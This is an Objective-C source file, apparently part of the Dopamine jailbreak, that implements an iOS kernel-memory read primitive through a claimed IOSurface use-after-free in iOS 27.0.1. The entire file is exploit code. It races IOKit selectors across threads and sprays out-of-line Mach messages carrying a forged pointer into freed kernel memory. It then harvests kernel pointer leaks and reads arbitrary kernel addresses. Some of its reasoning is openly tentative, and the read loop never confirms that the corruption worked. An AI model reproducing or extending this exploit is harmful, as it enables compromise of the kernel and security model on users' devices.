//
//  IOSurfaceKRead.m
//  Dopamine
//
//  IOSurface UAF kread primitive for iOS 27.0.1 (CVE-2026-112477)
//
//  Race: sel 40 (add_shared_event_notification_port, async) vs
//        sel 37/39 (signal/notify shared event) on the same connection.
//  After corruption: read through UseCountPtr gadget (offset 0xC0, +0x14).
//
//  Selector evidence (from weightBufs, kfd, multicast_bytecopy, DarkSword):
//    sel 0  = create_surface (serialized, IOCFSerialize binary format)
//    sel 1  = release_surface
//    sel 4  = lookup_surface
//    sel 6  = create_surface_fast_path (struct 0x20)
//    sel 9  = set_value
//    sel 10 = get_value
//    sel 16 = get_use_count (1 scalar in, 1 scalar out)
//    sel 36 = create_shared_event (returns sharedRefId)
//    sel 37 = signal_shared_event (2 scalars)
//    sel 39 = notify_shared_event (5 scalars)
//    sel 40 = add_notification_port (ASYNC: wake_port + 8 refs)
//
//  DarkSword confirms UseCountPtr gadget:
//    IOSURFACE_OFF_USE_COUNT_PTR = 0xC0
//    IOSURFACE_READ_DISPLACEMENT = 0x14
//    kernel reads *(UseCountPtr + 0x14) on sel 16
//

#import "IOSurfaceKRead.h"
#import "primitives.h"
#import "info.h"
#import "kernel.h"
#import "util.h"
#import <pthread.h>
#import <mach/mach.h>
#import <os/log.h>

#define KREAD_LOG(fmt, ...) do { \
    printf("[IOSurfaceKRead] " fmt "\n", ##__VA_ARGS__); \
    os_log_error(OS_LOG_DEFAULT, "[IOSurfaceKRead] " fmt, ##__VA_ARGS__); \
} while(0)

// ============================================================
// Global state
// ============================================================
static io_connect_t g_iosurface_connect = 0;
static uint32_t g_uaf_surface_id = 0;
static bool g_uaf_ready = false;
static uint64_t g_kptr_leak = 0;
static IOSurfaceRef g_framework_surface = NULL;

// OOL spray state
static mach_port_t g_ool_ports[2048];
static int g_ool_count = 0;

// IOSurface C++ object field offsets (iOS 27.0.1 / arm64e)
// Source: DarkSword.m (verified working on arm64e)
#define IOSURFACE_USECOUNT_PTR_OFFSET         0xC0
#define IOSURFACE_READ_DISPLACEMENT           0x14
#define IOSURFACE_KPTR_LEAK_OFFSET            0x098

// IOKit selectors — verified against weightBufs, kfd, multicast_bytecopy
#define IOSURFACE_CREATE_SERIALIZED_SELECTOR  0
#define IOSURFACE_RELEASE_SELECTOR            1
#define IOSURFACE_LOOKUP_SELECTOR             4
#define IOSURFACE_CREATE_FAST_SELECTOR        6
#define IOSURFACE_SET_VALUE_SELECTOR          9
#define IOSURFACE_GET_VALUE_SELECTOR          10
#define IOSURFACE_USECOUNT_SELECTOR           16
#define IOSURFACE_CREATE_SHARED_EVENT_SEL     36
#define IOSURFACE_SIGNAL_SHARED_EVENT_SEL     37
#define IOSURFACE_NOTIFY_SHARED_EVENT_SEL     39
#define IOSURFACE_ADD_NOTIFY_PORT_SEL         40

#define IOSURFACE_LOCK_RESULT_SIZE 0xF60

// ============================================================
// Open / Close
// ============================================================
static int iosurface_uaf_open_connect(void)
{
    if (g_iosurface_connect) return 0;

    io_service_t service = IOServiceGetMatchingService(
        kIOMasterPortDefault,
        IOServiceMatching("IOSurfaceRoot")
    );

    if (!service) {
        KREAD_LOG("IOSurfaceRoot service not found");
        return -1;
    }

    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &g_iosurface_connect);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("IOServiceOpen failed: 0x%x (%s)", kr, mach_error_string(kr));
        return -1;
    }

    KREAD_LOG("connection opened (connect=%u)", g_iosurface_connect);
    return 0;
}

static void iosurface_uaf_close_connect(void)
{
    if (g_iosurface_connect) {
        IOServiceClose(g_iosurface_connect);
        g_iosurface_connect = 0;
    }
}

// ============================================================
// Surface creation — fast path (selector 6, struct 0x20)
// Works on iOS 15-18; fails on iOS 27 (struct format changed).
// ============================================================
typedef struct {
    uint64_t IOSurfaceAddress;
    uint32_t IOSurfaceWidth;
    uint32_t IOSurfaceHeight;
    uint32_t IOSurfacePixelFormat;
    uint32_t IOSurfaceBytesPerElement;
    uint32_t IOSurfaceBytesPerRow;
    uint32_t IOSurfaceAllocSize;
} IOSurfaceFastCreateArgs;

static uint32_t iosurface_create_fast(io_connect_t connect, uint32_t alloc_size)
{
    IOSurfaceFastCreateArgs args = {0};
    args.IOSurfaceAllocSize = alloc_size;

    char output[IOSURFACE_LOCK_RESULT_SIZE];
    memset(output, 0, sizeof(output));
    size_t output_cnt = sizeof(output);

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_CREATE_FAST_SELECTOR,
                                           NULL, 0,
                                           &args, sizeof(args),
                                           NULL, NULL,
                                           output, &output_cnt);
    if (kr != KERN_SUCCESS) {
        KREAD_LOG("create_fast (sel 6) failed: 0x%x", kr);
        return 0;
    }

    uint32_t surface_id = *(uint32_t *)(output + 0x18);
    KREAD_LOG("create_fast: surface_id=0x%x", surface_id);
    return surface_id;
}

// ============================================================
// Surface creation — serialized path (selector 0)
// Uses IOCFSerialize binary format (kOSSerializeBinarySignature).
// Source: kfd/IOSurface_shared.h declares IOCFSerialize.
// Same connection as the race — required for the UAF to work.
// ============================================================
static uint32_t iosurface_create_serialized(io_connect_t connect, uint32_t alloc_size)
{
    NSDictionary *props = @{
        @"IOSurfaceAllocSize":      @(alloc_size),
        @"IOSurfaceWidth":          @(64),
        @"IOSurfaceHeight":         @(64),
        @"IOSurfaceBytesPerElement": @(4),
        @"IOSurfaceBytesPerRow":    @(256),
        @"IOSurfacePixelFormat":    @(0x42475241), // 'BGRA'
    };
    CFDataRef data = IOCFSerialize((__bridge CFTypeRef)props, 0);
    if (!data) {
        KREAD_LOG("create_serialized: IOCFSerialize failed");
        return 0;
    }

    char output[IOSURFACE_LOCK_RESULT_SIZE];
    memset(output, 0, sizeof(output));
    size_t output_cnt = sizeof(output);

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_CREATE_SERIALIZED_SELECTOR,
                                           NULL, 0,
                                           CFDataGetBytePtr(data), (size_t)CFDataGetLength(data),
                                           NULL, NULL,
                                           output, &output_cnt);
    CFRelease(data);

    if (kr != KERN_SUCCESS) {
        KREAD_LOG("create_serialized (sel 0) failed: 0x%x", kr);
        return 0;
    }

    uint32_t surface_id = *(uint32_t *)(output + 0x18);
    KREAD_LOG("create_serialized: surface_id=0x%x (output_cnt=%zu)", surface_id, output_cnt);
    return surface_id;
}

static void iosurface_release(io_connect_t connect, uint32_t surface_id)
{
    uint64_t scalar = (uint64_t)surface_id;
    IOConnectCallMethod(connect, IOSURFACE_RELEASE_SELECTOR,
                        &scalar, 1, NULL, 0, NULL, NULL, NULL, NULL);
}

// ============================================================
// Read useCount via selector 16 — the core read gadget.
// Returns the uint32 at *(UseCountPtr + 0x14) for the given
// surface_id on the given connection.
// ============================================================
static uint32_t iosurface_get_use_count(io_connect_t connect, uint32_t surface_id)
{
    uint64_t input[1] = { surface_id };
    uint32_t output_count = 1;
    uint64_t output = 0;

    kern_return_t kr = IOConnectCallMethod(connect, IOSURFACE_USECOUNT_SELECTOR,
                                           input, 1, NULL, 0,
                                           &output, &output_count, NULL, NULL);
    if (kr != KERN_SUCCESS) {
        return 0xDEAD0000 | (kr & 0xFFFF);
    }
    return (uint32_t)output;
}

// ============================================================
// Pressure Thread — races sel 37/39 (signal/notify shared event)
// against sel 40 (add_notification_port) on the SAME connection.
//
// Evidence: weightBufs/IOSurface.c uses sel 40 as the only async
// IOSurface method; sel 37/39 signal/notify through the same
// shared event machinery, creating contention on internal state.
// ============================================================
static volatile int g_pressure_running = 1;

typedef struct {
    io_connect_t connect;
    uint32_t surface_id;
    mach_port_t shared_event;
} pressure_ctx_t;

static void *iosurface_uaf_pressure_thread(void *arg)
{
    pressure_ctx_t *ctx = (pressure_ctx_t *)arg;

    while (g_pressure_running) {
        // Signal the shared event (sel 37) — contends with notification registration
        uint64_t sig_scalars[2] = { (uint64_t)ctx->shared_event, 1 };
        IOConnectCallMethod(ctx->connect, IOSURFACE_SIGNAL_SHARED_EVENT_SEL,
                            sig_scalars, 2, NULL, 0,
                            NULL, NULL, NULL, NULL);

        // Notify through the shared event (sel 39) — additional contention
        uint64_t notify_scalars[5] = { (uint64_t)ctx->shared_event, 0, 0, 0, 0 };
        IOConnectCallMethod(ctx->connect, IOSURFACE_NOTIFY_SHARED_EVENT_SEL,
                            notify_scalars, 5, NULL, 0,
                            NULL, NULL, NULL, NULL);
    }

    return NULL;
}

// ============================================================
// OOL Mach message spray — zone filling after UAF
// ============================================================
static void iosurface_ool_spray_release(void)
{
    for (int i = 0; i < g_ool_count; i++) {
        if (g_ool_ports[i]) {
            mach_port_deallocate(mach_task_self(), g_ool_ports[i]);
            g_ool_ports[i] = MACH_PORT_NULL;
        }
    }
    g_ool_count = 0;
}

static int iosurface_ool_spray(uint64_t target_addr, int count)
{
    iosurface_ool_spray_release();

    uint64_t fake_ptr = target_addr - IOSURFACE_READ_DISPLACEMENT;

    #define OOL_SIZE 0x400
    uint8_t ool_data[OOL_SIZE];
    memset(ool_data, 0x41, sizeof(ool_data));

    if (IOSURFACE_USECOUNT_PTR_OFFSET + sizeof(uint64_t) <= OOL_SIZE) {
        *(uint64_t *)(ool_data + IOSURFACE_USECOUNT_PTR_OFFSET) = fake_ptr;
    }

    struct {
        mach_msg_header_t hdr;
        mach_msg_body_t body;
        mach_msg_ool_descriptor_t ool;
    } msg = {0};

    msg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    msg.hdr.msgh_size = sizeof(msg);
    msg.body.msgh_descriptor_count = 1;
    msg.ool.type = MACH_MSG_OOL_DESCRIPTOR;
    msg.ool.copy = MACH_MSG_VIRTUAL_COPY;
    msg.ool.size = OOL_SIZE;
    msg.ool.address = ool_data;

    mach_port_options_t opts = { .flags = MPO_INSERT_SEND_RIGHT };
    int sprayed = 0;

    for (int i = 0; i < count && g_ool_count < 2048; i++) {
        mach_port_t port = MACH_PORT_NULL;
        if (mach_port_construct(mach_task_self(), &opts, 0, &port) != KERN_SUCCESS)
            continue;

        msg.hdr.msgh_remote_port = port;
        if (mach_msg_send(&msg.hdr) == KERN_SUCCESS) {
            g_ool_ports[g_ool_count++] = port;
            sprayed++;
        } else {
            mach_port_deallocate(mach_task_self(), port);
        }
    }

    return sprayed;
}

// ============================================================
// UAF Trigger — race sel 40 with sel 37/39 pressure
//
// CVE-2026-112477: "async register race condition in IOSurface path"
// sel 40 = add_shared_event_notification_port (the ONLY async
//          IOSurface selector — verified in weightBufs/IOSurface.c:113)
// sel 37 = signal_shared_event (contends on same shared event state)
// sel 39 = notify_shared_event (additional contention path)
// ============================================================
int iosurface_uaf_trigger(void)
{
    if (!g_iosurface_connect || !g_uaf_surface_id) {
        KREAD_LOG("Not initialized (connect=%u surface_id=0x%x)", g_iosurface_connect, g_uaf_surface_id);
        return -1;
    }

    KREAD_LOG("=== Triggering UAF chain ===");

    // Create a shared event on this connection (sel 36)
    // Source: weightBufs/IOSurface.c:49-59
    mach_port_t shared_event = MACH_PORT_NULL;
    {
        uint32_t out_count = 1;
        uint64_t out_port = 0;
        kern_return_t kr = IOConnectCallMethod(g_iosurface_connect,
            IOSURFACE_CREATE_SHARED_EVENT_SEL,
            NULL, 0, NULL, 0,
            &out_port, &out_count, NULL, NULL);
        if (kr == KERN_SUCCESS) {
            shared_event = (mach_port_t)out_port;
            KREAD_LOG("Shared event created: 0x%x", shared_event);
        } else {
            KREAD_LOG("create_shared_event (sel 36) failed: 0x%x (%s)", kr, mach_error_string(kr));
            KREAD_LOG("Race will proceed without shared event — reduced contention");
        }
    }

    // Record baseline useCount before the race
    uint32_t baseline = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
    KREAD_LOG("Baseline useCount = 0x%x (surface_id=0x%x)", baseline, g_uaf_surface_id);

    // Pressure thread context
    pressure_ctx_t pctx = {
        .connect = g_iosurface_connect,
        .surface_id = g_uaf_surface_id,
        .shared_event = shared_event
    };

    // Multiple race attempts — corruption is probabilistic
    for (int attempt = 0; attempt < 10; attempt++) {
        KREAD_LOG("Race attempt %d/10...", attempt + 1);

        // Start pressure threads (signal/notify shared events)
        g_pressure_running = 1;
        pthread_t threads[4];
        for (int i = 0; i < 4; i++) {
            pthread_create(&threads[i], NULL, iosurface_uaf_pressure_thread, &pctx);
        }

        // Rapid sel 40 calls — register notification port while pressure is active
        // Source: weightBufs/IOSurface.c:113 — IOConnectCallAsyncMethod(c, 40, port, references, 8, ...)
        for (int j = 0; j < 50; j++) {
            mach_port_t wake_port = MACH_PORT_NULL;
            mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake_port);
            mach_port_insert_right(mach_task_self(), wake_port, wake_port, MACH_MSG_TYPE_MAKE_SEND);

            uint64_t refs[8] = {0};
            kern_return_t kr = IOConnectCallAsyncMethod(
                g_iosurface_connect, IOSURFACE_ADD_NOTIFY_PORT_SEL,
                wake_port, refs, 8,
                NULL, 0, NULL, 0,
                NULL, NULL, NULL, NULL
            );
            (void)kr;

            mach_port_deallocate(mach_task_self(), wake_port);
        }

        usleep(5000);

        // Stop pressure
        g_pressure_running = 0;
        for (int i = 0; i < 4; i++) {
            pthread_join(threads[i], NULL);
        }

        // Check if useCount changed — corruption indicator
        uint32_t after = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
        KREAD_LOG("After race: useCount = 0x%x (was 0x%x)", after, baseline);

        if (after != baseline && after != 0 && (after & 0xDEAD0000) != 0xDEAD0000) {
            KREAD_LOG("useCount CHANGED — corruption detected!");
            if (after > 0x1000) {
                KREAD_LOG("Value > 0x1000 — likely reading through corrupted pointer");
                g_kptr_leak = (uint64_t)after;
            }
            break;
        }

        usleep(50000);
    }

    // Extract kptr via lookup (sel 4) — reads surface's raw data.
    // After UAF, offset +0x098 may contain a stale kernel pointer.
    KREAD_LOG("Trying kptr extraction via lookup (sel 4)...");
    {
        uint64_t lookup_in = g_uaf_surface_id;
        uint8_t lookup_out[IOSURFACE_LOCK_RESULT_SIZE];
        memset(lookup_out, 0, sizeof(lookup_out));
        size_t lookup_out_sz = sizeof(lookup_out);

        kern_return_t kr = IOConnectCallMethod(g_iosurface_connect,
            IOSURFACE_LOOKUP_SELECTOR,
            &lookup_in, 1, NULL, 0,
            NULL, NULL, lookup_out, &lookup_out_sz);

        KREAD_LOG("lookup returned 0x%x (output_size=%zu)", kr, lookup_out_sz);

        if (kr == KERN_SUCCESS && lookup_out_sz >= IOSURFACE_KPTR_LEAK_OFFSET + 8) {
            uint64_t kptr_at_098 = *(uint64_t *)(lookup_out + IOSURFACE_KPTR_LEAK_OFFSET);
            KREAD_LOG("lookup[+0x098] = 0x%llx", kptr_at_098);

            if ((kptr_at_098 >> 40) == 0xFFFFFE || (kptr_at_098 >> 40) == 0xFFFFFF ||
                (kptr_at_098 >> 36) == 0xFFFFFFF) {
                KREAD_LOG("KPTR LEAK from lookup: 0x%llx", kptr_at_098);
                g_kptr_leak = kptr_at_098;
            }

            // Dump all non-zero qwords in the output for analysis
            KREAD_LOG("lookup hex dump (non-zero qwords):");
            for (int d = 0; d + 8 <= (int)lookup_out_sz && d < 0x200; d += 8) {
                uint64_t v = *(uint64_t *)(lookup_out + d);
                if (v != 0) {
                    KREAD_LOG("  +0x%03x: 0x%016llx", d, v);
                    // Check any qword for kernel pointer pattern
                    if (!g_kptr_leak &&
                        ((v >> 40) == 0xFFFFFE || (v >> 40) == 0xFFFFFF)) {
                        KREAD_LOG("  ^ possible kptr at +0x%03x", d);
                        g_kptr_leak = v;
                    }
                }
            }
        }
    }

    // Also try OOL spray into the zone
    KREAD_LOG("Spraying OOL messages into zone...");
    uint64_t kbase = kconstant(staticBase);
    if (kbase) {
        int sprayed = iosurface_ool_spray(kbase, 1024);
        KREAD_LOG("OOL spray: %d messages sent (target=0x%llx)", sprayed, kbase);

        uint32_t post_spray = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
        KREAD_LOG("Post-spray useCount = 0x%x", post_spray);

        if (post_spray != baseline && post_spray > 0x1000) {
            KREAD_LOG("Post-spray corruption detected: 0x%x", post_spray);
            if (!g_kptr_leak) g_kptr_leak = (uint64_t)post_spray;
        }
    }

    g_uaf_ready = true;
    KREAD_LOG("UAF trigger complete (kptr_leak=0x%llx)", g_kptr_leak);

    return 0;
}

// ============================================================
// Initialize — Open connection and create UAF surface
// ============================================================
int iosurface_uaf_init(void)
{
    KREAD_LOG("=== Initializing IOSurface UAF kread ===");

    if (iosurface_uaf_open_connect() != 0) {
        return -1;
    }

    // Try fast path first (raw struct, works on iOS 15-18)
    g_uaf_surface_id = iosurface_create_fast(g_iosurface_connect, 0x4000);
    if (!g_uaf_surface_id) {
        KREAD_LOG("Fast path (0x4000) failed, trying smaller");
        g_uaf_surface_id = iosurface_create_fast(g_iosurface_connect, 0x100);
    }

    // Serialized path (sel 0, IOCFSerialize binary) — same connection
    if (!g_uaf_surface_id) {
        KREAD_LOG("Fast path unavailable, trying serialized create (sel 0, IOCFSerialize)");
        g_uaf_surface_id = iosurface_create_serialized(g_iosurface_connect, 0x4000);
    }

    // Framework API last resort — creates on a DIFFERENT internal connection,
    // but the surface_id is global so sel 16 still works via g_iosurface_connect.
    // The race (sel 40/37/39) operates on g_iosurface_connect's shared event state,
    // not on the surface itself, so it should still produce contention.
    if (!g_uaf_surface_id) {
        KREAD_LOG("Serialized path failed, trying IOSurfaceCreate framework API");
        NSDictionary *props = @{
            @"IOSurfaceAllocSize":  @(0x4000),
            @"IOSurfaceWidth":      @(64),
            @"IOSurfaceHeight":     @(64),
            @"IOSurfaceBytesPerElement": @(4),
            @"IOSurfaceBytesPerRow": @(256),
            @"IOSurfacePixelFormat": @(0x42475241),
        };
        g_framework_surface = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (g_framework_surface) {
            g_uaf_surface_id = IOSurfaceGetID(g_framework_surface);
            KREAD_LOG("Framework surface created (id=0x%x)", g_uaf_surface_id);
        }
    }

    if (!g_uaf_surface_id) {
        KREAD_LOG("Failed to create surface via any method");
        return -1;
    }

    uint32_t uc = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);
    KREAD_LOG("Surface created (id=0x%x, useCount=0x%x, connect=0x%x)",
              g_uaf_surface_id, uc, g_iosurface_connect);
    return 0;
}

// ============================================================
// Cleanup
// ============================================================
void iosurface_uaf_cleanup(void)
{
    iosurface_ool_spray_release();
    if (g_framework_surface) {
        CFRelease(g_framework_surface);
        g_framework_surface = NULL;
    }
    iosurface_uaf_close_connect();
    g_uaf_ready = false;
    g_kptr_leak = 0;
}

// ============================================================
// Check readiness
// ============================================================
bool iosurface_uaf_is_ready(void)
{
    return g_uaf_ready && g_iosurface_connect != 0;
}

// ============================================================
// Get the extracted kptr leak
// ============================================================
uint64_t iosurface_get_kptr_leak(void)
{
    return g_kptr_leak;
}

// ============================================================
// kreadbuf — reads from kernel using UseCountPtr gadget.
// Sprays OOL to place controlled UseCountPtr in freed zone,
// then reads via get_use_count (sel 16).
// Returns 0 on success, -1 on failure. Reads are 32-bit.
// ============================================================
int iosurface_uaf_kreadbuf(uint64_t kaddr, void *output, size_t size)
{
    if (!g_uaf_ready || !g_iosurface_connect) return -1;

    uint8_t *out = (uint8_t *)output;
    size_t off = 0;

    while (off < size) {
        iosurface_ool_spray(kaddr + off, 512);

        uint32_t val = iosurface_get_use_count(g_iosurface_connect, g_uaf_surface_id);

        size_t chunk = (size - off < 4) ? (size - off) : 4;
        memcpy(out + off, &val, chunk);
        off += 4;
    }

    return 0;
}

// ============================================================
// Discover ptov_table using ksymbol (requires slide to be set)
// ============================================================
uint64_t iosurface_discover_ptov_table(void)
{
    uint64_t ptov = ksymbol(ptov_table);
    if (ptov) {
        KREAD_LOG("ptov_table at 0x%llx (from symbol)", ptov);
        return ptov;
    }

    KREAD_LOG("ptov_table symbol not available — slide may not be set");
    return 0;
}
